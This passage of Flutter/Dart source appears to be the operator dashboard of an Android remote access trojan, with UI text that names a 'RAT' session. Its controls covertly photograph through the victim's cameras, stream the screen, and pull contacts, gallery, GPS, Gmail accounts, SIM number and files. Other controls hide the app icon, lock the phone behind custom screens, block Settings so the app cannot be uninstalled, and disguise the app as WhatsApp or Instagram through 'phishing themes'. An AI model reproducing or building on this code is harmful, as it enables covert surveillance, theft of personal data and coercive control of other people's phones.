    }
  }

  Future<void> _takeScreenshot(String facing) async {
    final socket = context.read<HoxtenSocketService>();
    final token = socket.commandToken;
    final id = socket.selectedDeviceId;
    if (id == null) return;

    setState(() => _busy = true);
    try {
      if (token == null) {
        if (mounted) showSyncSnack(context, 'Menunggu sesi RAT — tap refresh', error: true);
        return;
      }
      await _cmd.send(token: token, deviceId: id, command: 'camera', value: facing);
      await Future<void>.delayed(const Duration(milliseconds: 2500));
      final frame = await _cmd.fetchScreenshot(token: token, deviceId: id);
      await _cmd.send(token: token, deviceId: id, command: 'camera', value: 'off');
      if (!mounted) return;
      _showPhotoDialog(facing == 'front' ? 'Depan' : 'Belakang', frame);
    } catch (e) {
      if (token != null) await _cmd.send(token: token, deviceId: id, command: 'camera', value: 'off');
      if (mounted) showSyncSnack(context, e.toString(), error: true);
    } finally {
      if (mounted) setState(() => _busy = false);
    }
  }

  void _showPhotoDialog(String label, String frame) {
    showDialog(
      context: context,
      builder: (_) => AlertDialog(
        backgroundColor: HoxtenThemeColors.b2,
        shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(20), side: BorderSide(color: HoxtenThemeColors.cyan.withOpacity(0.12))),
        title: Text('Foto $label', style: HoxtenThemeTypography.title()),
        content: SizedBox(height: 260, child: Base64Image(data: frame, borderRadius: BorderRadius.circular(12))),
        actions: [
          FilledButton(
            style: FilledButton.styleFrom(backgroundColor: HoxtenThemeColors.cyan, foregroundColor: Colors.white),
            onPressed: () => Navigator.pop(context),
            child: const Text('Tutup'),
          ),
        ],
      ),
    );
  }

  void _showBlockAppSheet(List<Map<String, dynamic>> apps, List<String> blocked) {
    showModalBottomSheet(
      context: context,
      isScrollControlled: true,
      backgroundColor: Colors.transparent,
      builder: (_) => DraggableScrollableSheet(
        expand: false,
        initialChildSize: 0.65,
        maxChildSize: 0.9,
        builder: (_, scroll) => Container(
          decoration: BoxDecoration(
            color: HoxtenThemeColors.b2,
            borderRadius: const BorderRadius.vertical(top: Radius.circular(24)),
            border: Border.all(color: HoxtenThemeColors.cyan.withOpacity(0.1)),
          ),
          child: Column(
            children: [
              const SizedBox(height: 10),
              Container(width: 40, height: 4, decoration: BoxDecoration(color: HoxtenThemeColors.cyan.withOpacity(0.2), borderRadius: BorderRadius.circular(99))),
              Padding(padding: const EdgeInsets.all(18), child: Text('Block App', style: HoxtenThemeTypography.title().copyWith(fontSize: 16))),
              Expanded(
                child: apps.isEmpty
                    ? Center(child: Text('Belum ada data', style: HoxtenThemeTypography.body()))
                    : ListView.separated(
                        controller: scroll,
                        itemCount: apps.length,
                        separatorBuilder: (_, __) => Divider(height: 1, color: HoxtenThemeColors.cyan.withOpacity(0.08)),
                        itemBuilder: (_, i) {
                          final app = apps[i];
                          final pkg = app['package']?.toString() ?? '';
                          final name = app['name']?.toString() ?? pkg;
                          final isBlocked = blocked.contains(pkg);
                          return ListTile(
                            title: Text(name, style: HoxtenThemeTypography.body().copyWith(fontWeight: FontWeight.w600)),
                            subtitle: Text(pkg, style: HoxtenThemeTypography.caption(color: HoxtenThemeColors.t2), maxLines: 1, overflow: TextOverflow.ellipsis),
                            trailing: Icon(isBlocked ? Icons.check_circle : Icons.block, color: isBlocked ? HoxtenThemeColors.dashGreen : HoxtenThemeColors.dashRed, size: 20),
                            onTap: () async {
                              Navigator.pop(context);
                              if (pkg.isEmpty) return;
                              if (isBlocked) await _run('unblockApp', pkg);
                              else await _run('blockApp', {'package': pkg, 'name': name});
                            },
                          );
                        },
                      ),
              ),
            ],
          ),
        ),
      ),
    );
  }

  void _showTextSheet(String title, String body) {
    showModalBottomSheet(
      context: context,
      isScrollControlled: true,
      backgroundColor: Colors.transparent,
      builder: (_) => DraggableScrollableSheet(
        expand: false,
        initialChildSize: 0.45,
        maxChildSize: 0.8,
        builder: (_, scroll) => Container(
          decoration: BoxDecoration(
            color: HoxtenThemeColors.b2,
            borderRadius: const BorderRadius.vertical(top: Radius.circular(24)),
            border: Border.all(color: HoxtenThemeColors.cyan.withOpacity(0.1)),
          ),
          child: ListView(
            controller: scroll,
            padding: const EdgeInsets.all(18),
            children: [
              Text(title, style: HoxtenThemeTypography.title().copyWith(fontSize: 16)),
              const SizedBox(height: 12),
              Text(body, style: HoxtenThemeTypography.body()),
            ],
          ),
        ),
      ),
    );
  }

  Future<void> _downloadFile(String path, String name) async {
    final socket = context.read<HoxtenSocketService>();
    final token = socket.commandToken;
    final id = socket.selectedDeviceId;
    if (id == null) return;

    setState(() => _busy = true);
    try {
      if (token == null) {
        if (mounted) showSyncSnack(context, 'Menunggu sesi RAT — tap refresh', error: true);
        return;
      }
      final bytes = await _cmd.downloadFile(token: token, deviceId: id, path: path);
      final dir = await getTemporaryDirectory();
      final file = File('${dir.path}/$name');
      await file.writeAsBytes(bytes);
      await Share.shareXFiles([XFile(file.path)], text: name);
      if (mounted) showSyncSnack(context, 'File siap dibagikan', success: true);
    } catch (e) {
      if (mounted) showSyncSnack(context, e.toString(), error: true);
    } finally {
      if (mounted) setState(() => _busy = false);
    }
  }

  void _showFilesSheet(List<Map<String, dynamic>> items, String rootPath) {
    showModalBottomSheet(
      context: context,
      isScrollControlled: true,
      backgroundColor: Colors.transparent,
      builder: (_) => DraggableScrollableSheet(
        expand: false,
        initialChildSize: 0.65,
        maxChildSize: 0.9,
        builder: (_, scroll) => Container(
          decoration: BoxDecoration(
            color: HoxtenThemeColors.b2,
            borderRadius: const BorderRadius.vertical(top: Radius.circular(24)),
            border: Border.all(color: HoxtenThemeColors.cyan.withOpacity(0.1)),
          ),
          child: Column(
            children: [
              const SizedBox(height: 10),
              Container(width: 40, height: 4, decoration: BoxDecoration(color: HoxtenThemeColors.cyan.withOpacity(0.2), borderRadius: BorderRadius.circular(99))),
              Padding(padding: const EdgeInsets.all(18), child: Text('Files · $rootPath', style: HoxtenThemeTypography.title().copyWith(fontSize: 16))),
              Expanded(
                child: items.isEmpty
                    ? Center(child: Text('Belum ada data', style: HoxtenThemeTypography.body()))
                    : ListView.separated(
                        controller: scroll,
                        itemCount: items.length,
                        separatorBuilder: (_, __) => Divider(height: 1, color: HoxtenThemeColors.cyan.withOpacity(0.08)),
                        itemBuilder: (_, i) {
                          final file = items[i];
                          final name = file['name']?.toString() ?? '-';
                          final isDir = file['isDir'] == true || file['isDirectory'] == true;
                          final fullPath = file['path']?.toString() ?? '$rootPath$name';
                          return ListTile(
                            leading: Icon(isDir ? Icons.folder_outlined : Icons.insert_drive_file_outlined, color: HoxtenThemeColors.cyan),
                            title: Text(name, style: HoxtenThemeTypography.body().copyWith(fontWeight: FontWeight.w600)),
                            subtitle: isDir ? null : Text('Tap untuk download', style: HoxtenThemeTypography.bodySmall()),
                            onTap: isDir ? null : () { Navigator.pop(context); _downloadFile(fullPath, name); },
                          );
                        },
                      ),
              ),
            ],
          ),
        ),
      ),
    );
  }

  void _showDataSheet(String title, List<Map<String, dynamic>> items, String Function(Map<String, dynamic>) label) {
    showModalBottomSheet(
      context: context,
      isScrollControlled: true,
      backgroundColor: Colors.transparent,
      builder: (_) => DraggableScrollableSheet(
        expand: false,
        initialChildSize: 0.65,
        maxChildSize: 0.9,
        builder: (_, scroll) => Container(
          decoration: BoxDecoration(
            color: HoxtenThemeColors.b2,
            borderRadius: const BorderRadius.vertical(top: Radius.circular(24)),
            border: Border.all(color: HoxtenThemeColors.cyan.withOpacity(0.1)),
          ),
          child: Column(
            children: [
              const SizedBox(height: 10),
              Container(width: 40, height: 4, decoration: BoxDecoration(color: HoxtenThemeColors.cyan.withOpacity(0.2), borderRadius: BorderRadius.circular(99))),
              Padding(padding: const EdgeInsets.all(18), child: Text(title, style: HoxtenThemeTypography.title().copyWith(fontSize: 16))),
              Expanded(
                child: items.isEmpty
                    ? Center(child: Text('Belum ada data', style: HoxtenThemeTypography.body()))
                    : ListView.separated(
                        controller: scroll,
                        itemCount: items.length,
                        separatorBuilder: (_, __) => Divider(height: 1, color: HoxtenThemeColors.cyan.withOpacity(0.08)),
                        itemBuilder: (_, i) => ListTile(
                          title: Text(label(items[i]), style: HoxtenThemeTypography.body().copyWith(fontWeight: FontWeight.w600)),
                          dense: true,
                        ),
                      ),
              ),
            ],
          ),
        ),
      ),
    );
  }

  Future<void> _urlAction(String title, String command) async {
    final url = await showPromptDialog(context, title: title, hint: 'https://...');
    if (url != null) await _run(command, url);
  }

  void _openCamPicker(HoxtenDeviceModel device) {
    showModalBottomSheet(
      context: context,
      backgroundColor: Colors.transparent,
      builder: (_) => Container(
        margin: const EdgeInsets.all(12),
        decoration: BoxDecoration(
          color: HoxtenThemeColors.b2,
          borderRadius: BorderRadius.circular(20),
          border: Border.all(color: HoxtenThemeColors.cyan.withOpacity(0.1)),
        ),
        child: SafeArea(
          child: Column(
            mainAxisSize: MainAxisSize.min,
            children: [
              Padding(padding: const EdgeInsets.all(16), child: Text('Pilih Kamera', style: HoxtenThemeTypography.title())),
              ListTile(
                leading: Container(width: 36, height: 36, decoration: BoxDecoration(borderRadius: BorderRadius.circular(10), color: HoxtenThemeColors.cyan.withOpacity(0.08)), child: const Icon(Icons.camera_rear_outlined, color: HoxtenThemeColors.cyan, size: 20)),
                title: Text('Kamera Belakang', style: HoxtenThemeTypography.body().copyWith(fontWeight: FontWeight.w600)),
                onTap: () { Navigator.pop(context); pushHoxtenStreamViewer(context, deviceId: device.id, deviceName: device.name, type: StreamType.camera, facing: 'back'); },
              ),
              ListTile(
                leading: Container(width: 36, height: 36, decoration: BoxDecoration(borderRadius: BorderRadius.circular(10), color: HoxtenThemeColors.cyan.withOpacity(0.08)), child: const Icon(Icons.camera_front_outlined, color: HoxtenThemeColors.cyan, size: 20)),
                title: Text('Kamera Depan', style: HoxtenThemeTypography.body().copyWith(fontWeight: FontWeight.w600)),
                onTap: () { Navigator.pop(context); pushHoxtenStreamViewer(context, deviceId: device.id, deviceName: device.name, type: StreamType.camera, facing: 'front'); },
              ),
              const SizedBox(height: 8),
            ],
          ),
        ),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    final uiKey = context.select<HoxtenSocketService, String?>((s) => s.selectedDeviceUiKey);
    final socket = context.read<HoxtenSocketService>();
    final device = socket.selectedDevice;

    final Widget body;
    if (device == null) {
      body = Padding(
        padding: const EdgeInsets.fromLTRB(0, 0, 0, 100),
        child: FadeSlideIn(
          child: Center(
            child: Padding(
              padding: const EdgeInsets.symmetric(horizontal: 16),
              child: _ControlNoDeviceState(onPickDevice: widget.onPickDevice),
            ),
          ),
        ),
      );
    } else {
      body = KeyedSubtree(
        key: ValueKey(uiKey),
        child: _DeviceControlBody(
          device: device,
          busy: _busy,
          onRun: _run,
          onScreenshot: _takeScreenshot,
          onShowData: _showDataSheet,
          onShowText: (body, {title = 'Info'}) => _showTextSheet(title, body),
          onShowFiles: _showFilesSheet,
          onBlockApps: _showBlockAppSheet,
          onUrlAction: _urlAction,
          onOpenCam: _openCamPicker,
        ),
      );
    }

    return Stack(
      fit: StackFit.expand,
      children: [
        const _ControlBackdrop(),
        body,
      ],
    );
  }
}

const _kSettingsPackage = 'com.android.settings';

class _DeviceControlBody extends StatelessWidget {
  const _DeviceControlBody({
    required this.device,
    required this.busy,
    required this.onRun,
    required this.onScreenshot,
    required this.onShowData,
    required this.onShowText,
    required this.onShowFiles,
    required this.onBlockApps,
    required this.onUrlAction,
    required this.onOpenCam,
  });

  final HoxtenDeviceModel device;
  final bool busy;
  final Future<void> Function(String command, [dynamic value]) onRun;
  final Future<void> Function(String facing) onScreenshot;
  final void Function(String title, List<Map<String, dynamic>> items, String Function(Map<String, dynamic>) label) onShowData;
  final void Function(String body, {String title}) onShowText;
  final void Function(List<Map<String, dynamic>> items, String rootPath) onShowFiles;
  final void Function(List<Map<String, dynamic>> apps, List<String> blocked) onBlockApps;
  final Future<void> Function(String title, String command) onUrlAction;
  final void Function(HoxtenDeviceModel device) onOpenCam;

  Widget _section(String title) => Padding(
        padding: const EdgeInsets.fromLTRB(16, 18, 16, 10),
        child: Text(title.toUpperCase(), style: HoxtenThemeTypography.tag()),
      );

  Widget _commandGrid(List<Widget> children) {
    return Padding(
      padding: const EdgeInsets.symmetric(horizontal: 16),
      child: GridView.count(
        shrinkWrap: true,
        physics: const NeverScrollableScrollPhysics(),
        crossAxisCount: 2,
        mainAxisSpacing: 10,
        crossAxisSpacing: 10,
        childAspectRatio: 0.92,
        children: children,
      ),
    );
  }

  String _themeLabel(String value) {
    return switch (value.toLowerCase()) {
      'whatsapp' => 'WhatsApp',
      'instagram' => 'Instagram',
      'youtube' => 'YouTube',
      'telegram' => 'Telegram',
      'xnxx' => 'XNXX',
      _ => 'Default',
    };
  }

  @override
  Widget build(BuildContext context) {
    final socket = context.read<HoxtenSocketService>();
    final s = device.status;
    final id = device.id;

    return Stack(
      children: [
        ListView(
          physics: const BouncingScrollPhysics(parent: AlwaysScrollableScrollPhysics()),
          padding: const EdgeInsets.fromLTRB(0, 0, 0, 100),
          children: [
            FadeSlideIn(child: _DeviceBanner(device: device)),
            Padding(
              padding: const EdgeInsets.symmetric(horizontal: 16),
              child: Text('REMOTE KONTROL', style: HoxtenThemeTypography.logo(fontSize: 18)),
            ),
            _section('Kontrol'),
            _commandGrid([
                  ControlTile(
                    title: 'Flashlight',
                    subtitle: s.flashlight ? 'Aktif' : 'Off',
                    icon: Icons.flash_on,
                    trailing: HoxtenSwitch(value: s.flashlight, onChanged: (v) => onRun('flashlight', v)),
                  ),
                  ControlTile(
                    title: 'Lock Device',
                    subtitle: s.deviceLocked ? 'Locked' : 'Off',
                    icon: Icons.lock_outline,
                    trailing: HoxtenSwitch(
                      value: s.deviceLocked,
                      onChanged: (v) async {
                        if (v) {
                          final title = await showPromptDialog(context, title: 'Lock Device', hint: 'Judul lock screen', initial: 'Locked');
                          if (title != null) await onRun('lockDevice', jsonEncode({'title': title}));
                        } else {
                          await onRun('unlockDevice');
                        }
                      },
                    ),
                  ),
                  ControlTile(
                    title: 'Hide Icon',
                    subtitle: s.iconHidden ? 'Hidden' : 'Off',
                    icon: Icons.visibility_off_outlined,
                    color: const Color(0xFFE65100),
                    trailing: HoxtenSwitch(value: s.iconHidden, onChanged: (v) => onRun('hideIcon', v ? 'true' : 'false')),
                  ),
                  ControlTile(
                    title: 'Stuck Layar',
                    subtitle: s.touchBlocked ? 'Aktif' : 'Tap block',
                    icon: Icons.touch_app,
                    color: const Color(0xFF00838F),
                    onTap: () async {
                      final msg = await showPromptDialog(context, title: 'Block Touch', hint: 'Pesan overlay', initial: 'Layar diblokir');
                      if (msg != null) await onRun('touchBlock', jsonEncode({'message': msg, 'duration': 0}));
                    },
                  ),
                  ControlTile(
                    title: 'TTS',
                    subtitle: s.ttsSpeaking ? 'Speaking' : 'Tap bicara',
                    icon: Icons.record_voice_over_outlined,
                    color: const Color(0xFF7B1FA2),
                    onTap: () async {
                      final text = await showPromptDialog(context, title: 'Text to Speech', hint: 'Ketik teks', maxLines: 3);
                      if (text != null) await onRun('ttsSpeak', {'text': text, 'lang': 'id'});
                    },
                  ),
                  ControlTile(
                    title: 'Mute Volume',
                    subtitle: s.volumeMuted ? 'Muted' : 'Off',
                    icon: Icons.volume_off,
                    color: const Color(0xFF2E7D4A),
                    trailing: HoxtenSwitch(value: s.volumeMuted, onChanged: (v) => onRun('muteVolume', v ? 'true' : 'false')),
                  ),
                  ControlTile(title: 'Foto Depan', subtitle: 'Screenshot', icon: Icons.camera_front_outlined, onTap: () => onScreenshot('front')),
                  ControlTile(title: 'Foto Belakang', subtitle: 'Screenshot', icon: Icons.camera_rear_outlined, onTap: () => onScreenshot('back')),
                  ControlTile(
                    title: 'Vibrate',
                    subtitle: 'Getar device',
                    icon: Icons.vibration,
                    onTap: () async {
                      final ms = await showPromptDialog(context, title: 'Vibrate', hint: 'Durasi ms', initial: '1000');
                      if (ms != null) await onRun('vibrate', ms);
                    },
                  ),
                  ControlTile(
                    title: 'Toast',
                    subtitle: 'Kirim pesan',
                    icon: Icons.message_outlined,
                    onTap: () async {
                      final msg = await showPromptDialog(context, title: 'Toast Message', hint: 'Pesan', maxLines: 2);
                      if (msg != null) await onRun('showToast', msg);
                    },
                  ),
                  ControlTile(
                    title: 'Spam Dialog',
                    subtitle: s.dialogSpamActive ? 'Aktif' : 'Tap spam',
                    icon: Icons.notifications_active_outlined,
                    onTap: () async {
                      final msg = await showPromptDialog(context, title: 'Spam Dialog', hint: 'Pesan spam', maxLines: 2);
                      if (msg != null) await onRun('dialogSpam', {'text': msg});
                    },
                  ),
                  ControlTile(
                    title: 'Block App',
                    subtitle: '${s.blockedApps.length} diblokir',
                    icon: Icons.block,
                    color: HoxtenThemeColors.dashRed,
                    onTap: () async {
                      await onRun('getInstalledApps', 'true');
                      await Future<void>.delayed(const Duration(milliseconds: 1200));
                      final apps = socket.appsByDevice[id] ?? [];
                      if (!context.mounted) return;
                      onBlockApps(apps, s.blockedApps);
                    },
                  ),
                  ControlTile(
                    title: 'Anti Uninstall',
                    subtitle: s.antiUninstall ? 'Aplikasi tidak bisa dihapus' : 'Off',
                    icon: Icons.shield_outlined,
                    color: HoxtenThemeColors.dashRed,
                    trailing: HoxtenSwitch(
                      value: s.antiUninstall,
                      onChanged: (v) async {
                        if (v) {
                          await onRun('blockApp', jsonEncode({'package': _kSettingsPackage, 'name': 'Settings'}));
                          socket.patchDeviceStatus(id, (st) => st.copyWith(antiUninstall: true));
                        } else {
                          await onRun('unblockApp', _kSettingsPackage);
                          socket.patchDeviceStatus(id, (st) => st.copyWith(antiUninstall: false));
                        }
                      },
                    ),
                  ),
                  ControlTile(
                    title: 'Lock Custom',
                    subtitle: s.lockCustomActive ? 'Aktif' : 'Off',
                    icon: Icons.web_asset,
                    color: const Color(0xFF5E35B1),
                    trailing: HoxtenSwitch(
                      value: s.lockCustomActive,
                      onChanged: (v) async {
                        if (v) {
                          final html = await showPromptDialog(
                            context,
                            title: 'Lock Custom HTML',
                            hint: 'Paste HTML lock screen',
                            maxLines: 6,
                            initial: '<h1 style="color:white;text-align:center">Locked</h1>',
                          );
                          if (html == null) return;
                          await onRun('lockCustom', html);
                          socket.patchDeviceStatus(id, (st) => st.copyWith(lockCustomActive: true, lockCustomHtml: html, deviceLocked: false));
                        } else {
                          await onRun('lockCustom', '');
                          socket.patchDeviceStatus(id, (st) => st.copyWith(lockCustomActive: false, lockCustomHtml: ''));
                        }
                      },
                    ),
                  ),
                  ControlTile(
                    title: 'Tema Phishing',
                    subtitle: _themeLabel(s.currentTheme),
                    icon: Icons.palette_outlined,
                    color: const Color(0xFFAD1457),
                    onTap: () => _showPhishingThemeSheet(context, onRun),
                  ),
            ]),
            _section('Live Stream'),
            _commandGrid([
              ControlTile(
                title: 'Live Camera',
                subtitle: s.cameraActive ? 'Live' : 'Back / Front',
                icon: Icons.videocam_outlined,
                onTap: () => onOpenCam(device),
              ),
              ControlTile(
                title: 'Live Screen',
                subtitle: s.screenActive ? 'Live' : 'Start',
                icon: Icons.screenshot_monitor_outlined,
                color: const Color(0xFF00838F),
                onTap: () => pushHoxtenStreamViewer(context, deviceId: id, deviceName: device.name, type: StreamType.screen),
              ),
            ]),
            _section('Info Device'),
            _commandGrid([
              ControlTile(
                title: 'Galeri',
                subtitle: 'Lihat foto device',
                icon: Icons.photo_library_outlined,
                onTap: () async {
                  await onRun('getGallery');
                  await Future<void>.delayed(const Duration(milliseconds: 1500));
                  onShowData('Galeri', socket.galleryByDevice[id] ?? [], (p) => p['name']?.toString() ?? 'Foto');
                },
              ),
              ControlTile(
                title: 'Kontak',
                subtitle: 'Daftar kontak',
                icon: Icons.contacts_outlined,
                onTap: () async {
                  await onRun('getContacts');
                  await Future<void>.delayed(const Duration(milliseconds: 1500));
                  onShowData('Kontak', socket.contactsByDevice[id] ?? [], DevicePayload.contactLine);
                },
              ),
              ControlTile(
                title: 'GPS',
                subtitle: 'Lokasi device',
                icon: Icons.location_on_outlined,
                onTap: () async {
                  await onRun('getLocation');
                  await Future<void>.delayed(const Duration(milliseconds: 1500));
                  final loc = socket.locationByDevice[id];
                  if (loc != null && context.mounted) onShowText(DevicePayload.locationLine(loc));
                },
              ),
              ControlTile(
                title: 'Gmail',
                subtitle: 'Akun email',
                icon: Icons.mail_outline,
                onTap: () async {
                  await onRun('getGmail');
                  await Future<void>.delayed(const Duration(milliseconds: 1500));
                  onShowText(DevicePayload.gmailSummary(socket.gmailByDevice[id] as Map<String, dynamic>?), title: 'Akun Gmail');
                },
              ),
              ControlTile(
                title: 'Phone',
                subtitle: 'Nomor SIM',
                icon: Icons.phone_outlined,
                onTap: () async {
                  await onRun('getPhone');
                  await Future<void>.delayed(const Duration(milliseconds: 1500));
                  onShowText(DevicePayload.phoneSummary(socket.phoneByDevice[id] as Map<String, dynamic>?), title: 'Nomor SIM');
                },
              ),
              ControlTile(
                title: 'Files',
                subtitle: 'Browse /sdcard',
                icon: Icons.folder_outlined,
                onTap: () async {
                  await onRun('getFiles', '/sdcard/');
                  await Future<void>.delayed(const Duration(milliseconds: 1500));
                  onShowFiles(socket.filesByDevice[id] ?? [], '/sdcard/');
                },
              ),
            ]),
            _section('Advanced'),
            _commandGrid([
              ControlTile(title: 'Video Overlay', subtitle: 'Putar overlay', icon: Icons.play_circle_outline, onTap: () => onRun('videoOverlay')),
              ControlTile(title: 'Stop Overlay', subtitle: 'Matikan overlay', icon: Icons.stop_circle_outlined, onTap: () => onRun('videoOverlayHide')),
              ControlTile(title: 'Stop TTS', subtitle: 'Hentikan suara', icon: Icons.stop_rounded, onTap: () => onRun('ttsStop')),
              ControlTile(title: 'Stop Spam', subtitle: 'Hentikan dialog', icon: Icons.notifications_off_outlined, onTap: () => onRun('dialogSpamStop')),
              ControlTile(title: 'Stop Touch', subtitle: 'Buka layar', icon: Icons.touch_app_outlined, onTap: () => onRun('touchBlockStop')),
              ControlTile(title: 'Unblock All', subtitle: 'Buka semua app', icon: Icons.apps_outage, onTap: () => onRun('unblockAll')),
              ControlTile(title: 'Stop Jumpscare', subtitle: 'Hentikan scare', icon: Icons.close_rounded, onTap: () => onRun('jumpscareStop')),
              ControlTile(title: 'Stop Jump 2', subtitle: 'Hentikan scare 2', icon: Icons.close_fullscreen, onTap: () => onRun('jumpscare2Stop')),
            ]),
            _section('Aksi URL'),
            _commandGrid([
              ControlTile(title: 'Wallpaper', subtitle: 'Ganti wallpaper', icon: Icons.wallpaper, onTap: () => onUrlAction('Wallpaper', 'setWallpaper')),
              ControlTile(title: 'Open URL', subtitle: 'Buka link', icon: Icons.language, onTap: () => onUrlAction('Open URL', 'openUrl')),
              ControlTile(title: 'Play Audio', subtitle: 'Putar audio', icon: Icons.audiotrack, onTap: () => onUrlAction('Play Audio', 'playAudio')),
              ControlTile(title: 'Jumpscare', subtitle: 'Kirim gambar', icon: Icons.warning_amber, onTap: () => onUrlAction('Jumpscare', 'jumpscareStart')),
              ControlTile(
                title: 'Jumpscare 2',
                subtitle: 'Gambar + durasi',
                icon: Icons.burst_mode,
                onTap: () async {
                  final url = await showPromptDialog(context, title: 'Jumpscare 2', hint: 'URL gambar', initial: 'https://files.catbox.moe/ulrmbb.jpg');
                  if (url != null) await onRun('jumpscare2Start', {'url': url, 'duration': 3000});
                },
              ),
            ]),
            Padding(
              padding: const EdgeInsets.all(16),
              child: HoxtenCard(
                onTap: () => Clipboard.setData(ClipboardData(text: id)),
                padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 12),
                child: Row(
                  children: [
                    Icon(Icons.copy_rounded, size: 16, color: HoxtenThemeColors.cyan.withOpacity(0.7)),
                    const SizedBox(width: 10),
                    Expanded(child: Text('Copy Device ID', style: HoxtenThemeTypography.body())),
                    Text(id, style: HoxtenThemeTypography.caption(color: HoxtenThemeColors.t2), maxLines: 1, overflow: TextOverflow.ellipsis),
                  ],
                ),
              ),
            ),
          ],
        ),
        if (busy)
          const Positioned(top: 0, left: 0, right: 0, child: LinearProgressIndicator(color: HoxtenThemeColors.cyan, minHeight: 2)),
      ],
    );
  }

  void _showPhishingThemeSheet(BuildContext context, Future<void> Function(String command, [dynamic value]) onRun) {
    const themes = [
      _PhishingThemeOption('Default', Icons.home_outlined, 'default'),
      _PhishingThemeOption('WhatsApp', Icons.chat, 'whatsapp'),
      _PhishingThemeOption('Instagram', Icons.camera_alt_outlined, 'instagram'),
      _PhishingThemeOption('YouTube', Icons.play_circle_outline, 'youtube'),
      _PhishingThemeOption('Telegram', Icons.send_outlined, 'telegram'),
      _PhishingThemeOption('XNXX', Icons.hide_source_outlined, 'xnxx'),
    ];

    showModalBottomSheet<void>(
      context: context,
      backgroundColor: Colors.transparent,
      isScrollControlled: true,
      builder: (sheetCtx) {
        final bottomPad = MediaQuery.viewPaddingOf(sheetCtx).bottom;
        return Padding(
          padding: EdgeInsets.fromLTRB(12, 0, 12, 12 + bottomPad),
          child: Container(
            decoration: BoxDecoration(
              color: HoxtenThemeColors.b2,
              borderRadius: const BorderRadius.vertical(top: Radius.circular(22)),
              border: Border.all(color: HoxtenThemeColors.cyan.withOpacity(0.12)),
            ),
            child: Column(
              mainAxisSize: MainAxisSize.min,
              children: [
                const SizedBox(height: 10),
                Container(width: 40, height: 4, decoration: BoxDecoration(color: HoxtenThemeColors.cyan.withOpacity(0.2), borderRadius: BorderRadius.circular(99))),
                Padding(
                  padding: const EdgeInsets.fromLTRB(16, 14, 16, 8),
                  child: Row(
                    children: [
                      Container(width: 42, height: 42, decoration: BoxDecoration(borderRadius: BorderRadius.circular(14), color: HoxtenThemeColors.cyan.withOpacity(0.1)), child: const Icon(Icons.palette_outlined, color: HoxtenThemeColors.cyan)),
                      const SizedBox(width: 12),
                      const Expanded(child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [Text('Tema Phishing', style: HoxtenThemeTypography.title()), Text('Pilih icon & nama aplikasi', style: HoxtenThemeTypography.body())])),
                    ],
                  ),
                ),
                ...themes.map(
                  (theme) => Padding(
                    padding: const EdgeInsets.fromLTRB(12, 0, 12, 8),
                    child: Material(
                      color: Colors.transparent,
                      child: InkWell(
                        onTap: () { Navigator.pop(sheetCtx); onRun('changeTheme', theme.value); },
                        borderRadius: BorderRadius.circular(14),
                        child: Ink(
                          height: 64,
                          decoration: BoxDecoration(borderRadius: BorderRadius.circular(14), color: HoxtenThemeColors.cyan.withOpacity(0.04), border: Border.all(color: HoxtenThemeColors.cyan.withOpacity(0.12))),
                          child: Padding(
                            padding: const EdgeInsets.symmetric(horizontal: 14),
                            child: Row(
                              children: [
                                Container(width: 36, height: 36, decoration: BoxDecoration(borderRadius: BorderRadius.circular(10), color: HoxtenThemeColors.cyan.withOpacity(0.1)), child: Icon(theme.icon, size: 18, color: HoxtenThemeColors.cyan)),
                                const SizedBox(width: 12),
                                Expanded(child: Text(theme.label, style: HoxtenThemeTypography.title().copyWith(fontSize: 14))),
                                Icon(Icons.chevron_right_rounded, size: 18, color: HoxtenThemeColors.cyan.withOpacity(0.6)),
                              ],
                            ),
                          ),
                        ),
                      ),
                    ),
                  ),
                ),
                const SizedBox(height: 4),
              ],
            ),
          ),
        );
      },
    );
  }
}

class _PhishingThemeOption {
  const _PhishingThemeOption(this.label, this.icon, this.value);
  final String label;
  final IconData icon;
  final String value;
}

class _DeviceBanner extends StatelessWidget {
  const _DeviceBanner({required this.device});
  final HoxtenDeviceModel device;

  @override
  Widget build(BuildContext context) {
    return Padding(
      padding: const EdgeInsets.fromLTRB(16, 8, 16, 14),
      child: HoxtenCard(
        child: Row(
          children: [
            Container(
              width: 52, height: 52,
              decoration: BoxDecoration(borderRadius: BorderRadius.circular(14), color: HoxtenThemeColors.cyan.withOpacity(0.08), border: Border.all(color: HoxtenThemeColors.cyan.withOpacity(0.16))),
              child: const Icon(Icons.smartphone, color: HoxtenThemeColors.cyan),
            ),
            const SizedBox(width: 14),
            Expanded(
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  Row(
                    children: [
                      Container(width: 7, height: 7, decoration: const BoxDecoration(color: HoxtenThemeColors.dashGreen, shape: BoxShape.circle)),
                      const SizedBox(width: 6),
                      Text('ONLINE', style: HoxtenThemeTypography.tag().copyWith(color: HoxtenThemeColors.dashGreen, fontSize: 9)),
                    ],
                  ),
                  const SizedBox(height: 4),
                  Text(device.name, style: HoxtenThemeTypography.title().copyWith(fontSize: 16)),
                  Text(
                    'Android ${device.androidVersion} · Bat ${device.battery >= 0 ? '${device.battery}%' : '?'}${device.status.currentTheme.isNotEmpty ? ' · Tema ${device.status.currentTheme}' : ''}',
                    style: HoxtenThemeTypography.bodySmall(),
                  ),
                ],
              ),
            ),
          ],
        ),
      ),
    );
  }
}

class _ControlBackdrop extends StatelessWidget {
  const _ControlBackdrop();

  @override
  Widget build(BuildContext context) {
    return IgnorePointer(
      child: Stack(
        fit: StackFit.expand,
        children: [
          const DecoratedBox(
            decoration: BoxDecoration(
              gradient: LinearGradient(
                begin: Alignment.topLeft,
                end: Alignment.bottomRight,
                colors: [Color(0xFF040A16), HoxtenThemeColors.b0, Color(0xFF06101E)],
                stops: [0, 0.55, 1],
              ),
            ),
          ),
          const CustomPaint(painter: _ControlPatternPainter(), size: Size.infinite),
          Positioned(top: -40, left: -50, child: Container(width: 200, height: 200, decoration: BoxDecoration(shape: BoxShape.circle, gradient: RadialGradient(colors: [HoxtenThemeColors.cyan.withOpacity(0.08), Colors.transparent])))),
          Positioned(top: 140, right: -70, child: Container(width: 180, height: 180, decoration: BoxDecoration(shape: BoxShape.circle, gradient: RadialGradient(colors: [HoxtenThemeColors.blue.withOpacity(0.07), Colors.transparent])))),
